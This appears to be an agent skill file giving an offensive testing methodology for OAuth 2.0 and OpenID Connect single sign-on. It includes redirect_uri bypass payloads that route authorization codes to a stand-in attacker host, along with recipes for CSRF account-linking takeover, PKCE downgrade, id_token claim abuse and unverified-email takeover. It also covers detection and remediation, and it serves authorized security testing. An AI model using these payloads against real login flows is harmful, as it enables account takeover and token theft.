---
name: godmode-oauth
description: "OAuth 2.0 / OpenID Connect attacks for authorized testing: redirect_uri validation bypass (path confusion, parameter pollution, suffix/subdomain tricks, open-redirect chaining), authorization-code and token leakage via Referer/redirect, missing/weak state leading to login CSRF and account takeover, PKCE downgrade, implicit-flow token theft, 'Sign in with X' account linking takeover, OIDC id_token flaws (missing iss/aud/nonce validation, alg confusion), and scope/consent abuse. Covers mapping the flow, intercepting authorization/token/userinfo requests, and Burp-driven PoC. Load when testing SSO, 'Login with Google/Facebook/GitHub', authorization endpoints, or any OAuth/OIDC callback."
version: "1.2.0"
last_verified: "2026-12-25"
category: auth
surface: "OAuth 2.0 / OpenID Connect SSO"
severity: critical
difficulty: advanced
triggers:
  - "oauth"
  - "oauth2"
  - "openid connect"
  - "oidc"
  - "sign in with google"
  - "social login"
  - "redirect_uri bypass"
  - "pkce downgrade"
  - "authorization code leak"
  - "sso account takeover"
tags:
  - oauth
  - oidc
  - sso
  - authentication
  - auth
mitre:
  - T1550.001
  - T1528
  - T1606.001
cwe:
  - CWE-601
  - CWE-352
  - CWE-287
owasp:
  - "A07:2021"
  - "A07:2025"
  - "A01:2021"
  - "A01:2025"
  - "WSTG-ATHZ-05"
capec:
  - CAPEC-196
tools:
  - burp-suite
  - oauth-ui
  - jwt_tool
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-jwt
  - godmode-auth-bypass
  - godmode-session-attacks
  - godmode-mfa-bypass
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — OAuth 2.0 authentication vulnerabilities"
    url: "https://portswigger.net/web-security/oauth"
    kind: docs
  - title: "RFC 9700 — Best Current Practice for OAuth 2.0 Security"
    url: "https://www.rfc-editor.org/rfc/rfc9700.html"
    date: "2025-01"
    kind: standard
  - title: "Praetorian — Attacking and Defending OAuth 2.0"
    url: "https://praetorian.com/blog/attacking-and-defending-oauth-2"
    kind: blog
  - title: "USENIX Security 2025 — Cross-App OAuth account takeover (COAT/CORF), Luo et al. (slides)"
    url: "https://www.usenix.org/system/files/sec25_slides_luo-kaixuan.pdf"
    date: "2025-08"
    kind: talk
  - title: "Innocenti, Golinelli, Onarlioglu, Mirheidari, Crispo, Kirda — OAuth 2.0 Redirect URI Validation Falls Short, Literally (ACSAC 2023)"
    url: "https://iris.unitn.it/retrieve/b509e005-69be-453d-9996-2b4f27d3bdea/3627106.3627140.pdf"
    date: "2023-12"
    kind: research
  - title: "PortSwigger Research — Top 10 web hacking techniques of 2024 (#10: Hijacking OAuth flows via cookie tossing)"
    url: "https://portswigger.net/research/top-10-web-hacking-techniques-of-2024"
    date: "2025-02-04"
    kind: research
  - title: "NVD — CVE-2026-27804 (Parse Server Google auth adapter accepts alg none)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2026-27804"
    date: "2026-02-25"
    kind: cve
  - title: "HackTricks — OAuth to Account Takeover"
    url: "https://book.hacktricks.xyz/pentesting-web/oauth-to-account-takeover"
    kind: research
  - title: "IETF — draft-ietf-oauth-security-topics-update (updates to OAuth 2.0 Security BCP)"
    url: "https://datatracker.ietf.org/doc/html/draft-ietf-oauth-security-topics-update"
    date: "2026"
    kind: standard
  - title: "Snyk Labs — Hijacking OAuth flows via cookie tossing"
    url: "https://labs.snyk.io/resources/hijacking-oauth-flows-via-cookie-tossing/"
    date: "2024-11-26"
    kind: research
---

# OAuth 2.0 / OIDC Attacks — Offensive Testing Methodology

OAuth and OpenID Connect move credentials and trust across a three-party dance (user, client app, identity provider). Almost every serious bug is a *delivery* flaw — an authorization code or token sent somewhere the attacker can read it, a callback the attacker controls, or a trust check the client forgot — rather than a broken crypto primitive. The payoff is usually full account takeover.

> **Authorization:** Only test OAuth flows for accounts and applications within a written, authorized scope. Account-takeover PoCs must use two test accounts you control — never a real user's identity. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Map the flow.** Proxy the login. Identify grant type (authorization code w/ or w/o PKCE, implicit, or legacy), the authorization endpoint, token endpoint, `redirect_uri`, `scope`, `state`, `nonce`, and `response_type`/`response_mode`.
2. **Attack `redirect_uri`** — if you can redirect the code/token off-platform, it's over.
3. **Attack `state`/`nonce`** — missing or unvalidated = login CSRF / account linking takeover.
4. **Attack the token exchange** — PKCE downgrade, code reuse, code substitution, client-secret leakage.
5. **Attack the trust checks** — for OIDC `id_token`: `iss`/`aud`/`exp`/`nonce`/signature; for "Sign in with X": email trust and account linking.
6. **Prove takeover between two test accounts**, then write up with the exact missing check.

---

## Reconnaissance & Surface Mapping

```text
# A typical authorization request to dissect:
GET /authorize?
    response_type=code
   &client_id=CLIENT
   &redirect_uri=https://client.example.com/callback
   &scope=openid%20email%20profile
   &state=RANDOM
   &nonce=RANDOM
   &code_challenge=...&code_challenge_method=S256    # PKCE present?
```

Record: Does `state` look random and get validated on return? Is `nonce` present and checked in the `id_token`? Is PKCE used? Where does the code/token land (query, fragment, POST)? Pull the IdP's `/.well-known/openid-configuration` for endpoints, supported `response_types`, and `jwks_uri` (feeds `godmode-jwt`).

---

## Detection & Triage

```text
# TRIAGE 1 — redirect_uri strictness (the master key)
#   Swap the registered redirect_uri for variants; watch whether the IdP issues a code to it.
#   Any acceptance of an attacker-reachable URL -> code/token theft.

# TRIAGE 2 — state presence & binding
#   Remove state; replay another session's callback; omit it on return.
#   Accepted -> login CSRF / forced-login / account-linking takeover.

# TRIAGE 3 — PKCE enforcement
#   Strip code_challenge from the authorization request but keep code_verifier at token exchange
#   (or vice-versa). Token issued -> PKCE downgrade.

# TRIAGE 4 — code/token reuse & lifetime
#   Reuse a consumed code; use an old code; check fragment vs query leakage into Referer.

# TRIAGE 5 — id_token trust (OIDC)
#   Swap iss, flip aud to another client_id, drop nonce -> does the client still log you in?

# TRIAGE 6 — email trust (social login)
#   Does the client require email_verified? Can a local account pre-exist the social login?
```

Decision tree (take the first branch that produces a reachable credential):

```text
redirect_uri accepts an attacker-reachable URL   -> capture code/token at collaborator. Usually ATO. CHASE FIRST.
  | host locked, path loose                        -> append/traversal, or open-redirect chain on registered host.
else state absent / unbound                        -> login CSRF + account-linking ATO (deliver callback to victim session).
else PKCE unbound (verifier w/o challenge)         -> stolen/intercepted codes are redeemable.
else code reusable / long-lived / leaks in Referer -> harvest + exchange.
else id_token aud/iss/nonce unchecked              -> replay a token minted for another (attacker) client.
else social login trusts email w/o email_verified  -> pre-ATO / unverified-email takeover.
else cookie tossing on client state cookie          -> fixate the flow in victim's browser (godmode-session-attacks).
```

---

## Exploitation

### 1. redirect_uri validation bypass

The IdP (and sometimes the client) must match `redirect_uri` **exactly** against registered values. Weak matching leaks the code/token. Probe, in order:

```text
# Path handling (registered: https://client.example.com/callback)
https://client.example.com/callback/../../attacker              # path traversal/normalization
https://client.example.com/callback/anything                    # prefix/startswith flaw
https://client.example.com/callback%2f@attacker.oast            # encoded path confusion
https://client.example.com/callback?x=https://attacker.oast     # param append

# Host handling
https://client.example.com.attacker.oast/callback               # suffix match flaw
https://attacker.oast/callback                                  # no validation
https://client.example.com@attacker.oast/callback               # userinfo trick
https://attacker.oast#@client.example.com/callback              # fragment trick
https://sub.client.example.com/callback                         # wildcard-subdomain abuse

# Scheme / open-redirect chaining
redirect_uri points at a legit endpoint on client that itself open-redirects to attacker
```

Path confusion and parameter pollution against `redirect_uri` checks were confirmed on 16 popular IdPs by Innocenti et al. (ACSAC 2023). If you can't move the host, find an **open redirect on the registered domain** and chain it: the code lands on the trusted callback, which forwards it (in the URL or `Referer`) to you.

### 2. Authorization code / token leakage

```text
# Referer leak: if the callback page loads attacker-controlled or third-party content,
#   the full callback URL (with ?code=... or #access_token=...) leaks via the Referer header.
# response_mode=fragment (implicit) exposes the token to any JS / Referer on the landing page.
# Open redirect after callback forwards code in the Location/URL.
```

A single leaked, still-valid authorization code can be exchanged for tokens if PKCE is absent or downgradable — see below.

### 3. state / CSRF / account-linking takeover

`state` binds the callback to the user who started the flow. If it's missing or unchecked:

```text
# Login CSRF / forced login: attacker completes a flow, captures their own callback URL
#   (code + their account), and tricks the victim's browser into visiting it ->
#   victim's session is silently logged into the ATTACKER's account (then victim enters data
#   attacker can later read), OR
# Account-linking takeover: on a site that links a social identity to an existing local account,
#   the attacker initiates "link my Google" and delivers the callback to the victim's
#   authenticated session -> the attacker's Google identity gets linked to the victim's account,
#   giving the attacker a permanent login to the victim's account.
```

`nonce` provides CSRF protection in OIDC; its absence is the OIDC-flavored version of this bug (RFC 9700).

### 4. PKCE downgrade

PKCE binds the code to the client instance via `code_verifier`. The AS must accept a `code_verifier` at the token endpoint **only if** a `code_challenge` was present in the authorization request (RFC 9700 §4.8). If it doesn't enforce that, a stolen code can be redeemed without the verifier — PKCE provides no protection.

```text
# Test: authorization request WITHOUT code_challenge, then token request WITH (or without)
#   code_verifier. If a token is returned, PKCE is downgradable -> intercepted codes are usable.
```

### 5. Implicit flow token theft

`response_type=token`/`id_token` returns credentials in the URL fragment to the browser: exposed to in-page JS, browser history, and Referer. If the app still supports implicit, force it and harvest tokens via any of the leakage channels above. RFC 9700 deprecates the implicit grant for exactly this reason.

### 6. "Sign in with X" account takeover (email trust)

Many apps map the IdP's `email` claim to a local account. Abuse:

```text
# Unverified email: register at an IdP with victim@target.com WITHOUT verifying it,
#   then "Sign in with X" -> if the client trusts email without checking email_verified,
#   you land in the victim's account.
# Pre-account-takeover: create the local account first with victim's email; when the victim
#   later uses social login, accounts merge into one you control.
# Provider confusion: link via a weaker IdP that doesn't verify email.
```

### 7. OIDC id_token flaws

Treat the `id_token` as a JWT (pivot to `godmode-jwt`) and separately check the OIDC-specific claims the client must validate:

```text
# iss  — does the client check the issuer? (accepting a token from a different/attacker IdP)
# aud  — is the token's audience == this client_id? (token issued for another client reused here)
# exp/iat/nbf — expiry enforced?
# nonce — does it match the value the client sent? (replay / injection)
# signature/alg — RS256->HS256 confusion, alg:none, jku/kid injection (see godmode-jwt)
# azp  — authorized party checked where multiple audiences allowed?
```

A missing `aud` check lets a token minted for a different, attacker-controlled client be replayed at the target. A missing `iss` check lets an attacker's own IdP forge identities.

---

## Payload Arsenal

The curated probes above cover the common path; the **full arsenal** — the complete `redirect_uri` bypass matrix, code/token leakage channels, state/nonce ATO patterns, token-exchange attacks (PKCE downgrade, code reuse/substitution, mix-up), id_token check list, email-trust abuse, cookie-tossing-against-the-flow, and scope/consent abuse — is in [`arsenal.md`](arsenal.md). Load it when probing a specific endpoint.

```text
# redirect_uri high-signal set (registered: https://client.example.com/callback)
https://client.example.com/callback/../../attacker          # path traversal
https://client.example.com.attacker.oast/callback           # suffix match
https://client.example.com@attacker.oast/callback           # userinfo
https://attacker.oast#@client.example.com/callback          # fragment confusion
?redirect_uri=https://client.example.com/callback&redirect_uri=https://attacker.oast   # pollution
# PKCE downgrade: authorize WITHOUT code_challenge, redeem WITH verifier -> token issued = downgraded
# state CSRF / linking ATO: deliver YOUR callback (code) to the victim's authenticated session
# id_token: flip aud -> another client_id; drop/replay nonce; swap iss -> attacker IdP
# social login: register victim@target at an IdP that skips email_verified
```

## Bypass Playbook

OAuth bugs are trust/validation flaws. High-signal moves (full set, each tied to the defense it defeats, in [`bypasses.md`](bypasses.md)):

- **redirect_uri exact-match:** append path/query for `startswith`; suffix/userinfo for host-substring; `%2f`/`%252f`/`\`/scheme-relative for decode-then-match; duplicate `redirect_uri` for single-value parsers; if the IdP is strict, attack the client's weaker callback (post-callback open redirect / Referer leak).
- **state/CSRF:** constant/known state, strip-on-return, deliver callback to the victim's authenticated session for linking ATO.
- **PKCE:** authorize without challenge then redeem with verifier; downgrade S256->plain; use a confidential path that also takes `client_secret`.
- **id_token:** missing `aud`/`iss`/`nonce`/`azp` checks; alg confusion/none/jku/kid (pivot `godmode-jwt`).
- **email trust:** ignored `email_verified`, auto-merge on matching email (pre-ATO), alias/case normalization collisions.
- **flow downgrade:** force implicit, downgrade `response_mode` to query/fragment, abuse device-code.

---

## Current Techniques & Recent CVEs

Verify any CVE and version against the vendor advisory before reporting.

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2026 | **OAuth 2.0 Security BCP update draft** (`draft-ietf-oauth-security-topics-update`) — extends RFC 9700 with threats found since; watch for new redirect/mix-up guidance | all OAuth 2.0 deployments | IETF datatracker; not yet final — track for the current baseline |
| 2025-01 | **RFC 9700 BCP** — exact string match of `redirect_uri` (§4.1.3); PKCE MUST for public clients, RECOMMENDED for confidential ones (§2.1.1); AS must reject a `code_verifier` when no challenge was sent (PKCE downgrade, §4.8.2); implicit grant SHOULD NOT be used (§2.1.2); mix-up defences (§4.4) | all OAuth 2.0 deployments | authoritative current guidance |
| 2024-11 | **OAuth flow hijack via cookie tossing** (#10, PortSwigger top 10 of 2024) — from a subdomain you control (XSS or user-hosted), set your own session cookie on the parent domain with a more specific `Path` (e.g. the OAuth callback); the victim's provider account gets linked to *your* account | multi-subdomain OAuth clients | Snyk Labs (Elliot Ward); GitPod CVE-2024-21583, fixed with a `__Host-` cookie |
| 2023-12 | **redirect_uri path confusion / parameter pollution** across 16 IdPs | loose redirect matching | Innocenti et al., ACSAC 2023 |
| 2025-08 | **COAT / CORF** — cross-app OAuth account takeover & request forgery in integration platforms | iPaaS / connected-app ecosystems; e.g. CVE-2023-36019 (Power Automate, CVSS 9.6) | USENIX Security 2025 |
| 2026-02/03 | **Social-login adapters trusting the id_token header** — Parse Server Google adapter accepted `alg:none` (CVE-2026-27804, fixed 8.6.3); Google/Apple/Facebook adapters skipped `aud` when the client id was unset (CVE-2026-30863, fixed 8.6.10) | SSO adapters verifying id_tokens themselves | cvelistV5 (CVSS 4.0 9.3 each); pivots to `godmode-jwt` |
| ongoing | **PKCE downgrade** — AS accepts verifier without a prior challenge | code flows that don't bind challenge<->verifier | RFC 9700 §4.8 |
| ongoing | **Account-linking takeover via missing state/email_verified** | "Sign in with X" | PortSwigger / HackTricks |

---

## Proving Impact (Safe PoC)

- Use **two accounts you control**: an "attacker" and a "victim," both test accounts. Demonstrate the attacker reading the victim account (or the victim's session landing in the attacker account) end to end.
- For redirect_uri bypass, capture the leaked `code`/token at your own collaborator host and show a single successful token exchange or one authenticated read. Redact live tokens in the report.
- Never run the PoC against a real third-party user's account or a production customer.

## Detection / Defender View

- **In logs (IdP):** authorization requests whose `redirect_uri` doesn't exactly match a registered value; codes redeemed from unexpected IPs/clients; implicit-grant usage where it should be off; token requests with `code_verifier` but no prior `code_challenge` (PKCE downgrade attempts); bursts of authorization requests for the same `client_id` with varying `redirect_uri` (enumeration).
- **Signatures/queries:** alert on `redirect_uri` host/path not in the registered set; alert on `id_token` audience mismatches at the client; monitor for authorization codes used more than once or after expiry; flag social-login merges where `email_verified` was false.
- **Hunt:** accounts linked to a new external identity shortly before a takeover; callback endpoints that open-redirect; login events with absent/constant `state`.

## Remediation

- **Exact-match `redirect_uri`** against a pre-registered allowlist (full scheme+host+path), no wildcards, no prefix/suffix matching, no post-registration normalization surprises (RFC 9700).
- **PKCE (S256) for every code flow** (RFC 9700: MUST for public clients, RECOMMENDED for confidential); enforce challenge<->verifier binding so a verifier is rejected without a prior challenge (§4.8.2).
- **Deprecate implicit/hybrid**; use the authorization-code grant with PKCE.
- **Bind `state` and `nonce`** to the user session and validate on return; treat absence as failure.
- **Validate `id_token` fully:** signature (pinned alg), `iss`, `aud`==client_id, `exp`, and `nonce` match; check `azp` with multiple audiences.
- **Email trust:** require `email_verified`; don't auto-merge social identities into existing accounts without an explicit, authenticated linking step.
- Short code lifetimes, one-time codes, and no credentials in URL fragments.

## Engagement Cheatsheet

```text
# 1. map flow: grant type, redirect_uri, state, nonce, PKCE, response_mode
# 2. redirect_uri: traversal | prefix | @userinfo | #fragment | .suffix | subdomain | open-redirect chain
# 3. state: remove it / replay / deliver callback to victim session (CSRF + linking ATO)
# 4. PKCE: authorize w/o challenge, redeem w/ verifier -> downgrade
# 5. code: reuse / old code / Referer leak / fragment leak
# 6. id_token: check iss, aud, exp, nonce, sig (-> godmode-jwt)
# 7. social login: unverified email / pre-ATO merge
# 8. prove ATO between two test accounts, redact tokens, report the missing check
```

## Pitfalls & OPSEC

- A redirect_uri that "works" in the browser but the IdP rejects isn't a finding — confirm the IdP actually issues the code to your URL.
- Codes are usually single-use and short-lived; capture and exchange quickly, and don't burn the victim's real code during a live test.
- `state`/`nonce` sometimes *look* random but aren't validated — test the validation, not the appearance.
- Account-linking PoCs can permanently attach identities; use throwaway test accounts and clean up.
- OIDC vs OAuth: `id_token` is for the client; `access_token` is for the resource server — don't confuse their validation requirements.

## Key References

- CWE-601 (open redirect), CWE-352 (CSRF), CWE-287; OWASP A07:2021/A07:2025, A01:2021/A01:2025, WSTG-ATHZ-05 (Testing for OAuth Weaknesses); CAPEC-196; ATT&CK T1550.001, T1528.
- PortSwigger Web Security Academy — OAuth 2.0 vulnerabilities — https://portswigger.net/web-security/oauth
- RFC 9700 — OAuth 2.0 Security Best Current Practice — https://www.rfc-editor.org/rfc/rfc9700.html
- Praetorian — Attacking and Defending OAuth 2.0 — https://praetorian.com/blog/attacking-and-defending-oauth-2
- USENIX Security 2025 — Cross-App OAuth ATO (COAT/CORF) — https://www.usenix.org/system/files/sec25_slides_luo-kaixuan.pdf
- Innocenti et al. — OAuth 2.0 Redirect URI Validation Falls Short, Literally (ACSAC 2023) — https://iris.unitn.it/retrieve/b509e005-69be-453d-9996-2b4f27d3bdea/3627106.3627140.pdf
- IETF — draft-ietf-oauth-security-topics-update — https://datatracker.ietf.org/doc/html/draft-ietf-oauth-security-topics-update
- Snyk Labs — Hijacking OAuth flows via cookie tossing (Elliot Ward, 2024-11-26) — https://labs.snyk.io/resources/hijacking-oauth-flows-via-cookie-tossing/
- PortSwigger — Top 10 web hacking techniques of 2024 — https://portswigger.net/research/top-10-web-hacking-techniques-of-2024
- NVD — CVE-2026-27804 (Parse Server alg:none) — https://nvd.nist.gov/vuln/detail/CVE-2026-27804
- HackTricks — OAuth to Account Takeover — https://book.hacktricks.xyz/pentesting-web/oauth-to-account-takeover
- Companion files: [`arsenal.md`](arsenal.md) (full attack set), [`bypasses.md`](bypasses.md) (validation-bypass playbook).
